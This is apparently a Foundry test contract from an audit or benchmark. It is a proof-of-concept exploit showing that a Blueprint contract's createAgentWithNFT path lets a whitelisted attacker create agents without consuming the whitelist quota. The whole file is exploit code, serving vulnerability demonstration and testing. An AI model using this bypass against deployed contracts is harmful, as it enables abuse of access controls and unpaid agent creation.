// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_96_L10_r1 is ExhibitHarness {
    MockERC721 private nft;
    address private attacker;

    function _setup() private {
        attacker = vm.addr(0xA11CE);
        _attacker(attacker);
        _protocol(address(blueprint));

        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(attacker);

        nft.mint(attacker, 1);
        nft.mint(attacker, 2);
        nft.mint(attacker, 3);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 1);
        mockToken.mint(attacker, 10);
        vm.prank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _bypassNFT(bytes32 pid, uint256 tokenId, string memory label) private returns (bool) {
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            pid,
            "proposal",
            address(0),
            "url",
            tokenId
        );
        vm.startPrank(attacker);
        bool ok = _bypass(label, address(blueprint), data);
        vm.stopPrank();
        return ok;
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _setup();

        assertTrue(_bypassNFT(keccak256("p1"), 1, "whitelistedCreateAgentWithNFT_1"), "bypass1 failed");
        assertEq(uint256(blueprint.whitelistUsers(attacker)), 1, "whitelist consumed after first NFT agent");

        assertTrue(_bypassNFT(keccak256("p2"), 2, "whitelistedCreateAgentWithNFT_2"), "bypass2 failed");
        assertEq(uint256(blueprint.whitelistUsers(attacker)), 1, "whitelist consumed after second NFT agent");

        vm.prank(attacker);
        blueprint.createAgentWithWhitelistUsers(keccak256("p3"), "proposal", address(0), "url", 3);
        assertEq(uint256(blueprint.whitelistUsers(attacker)), 2, "whitelist quota not consumed");
    }
}
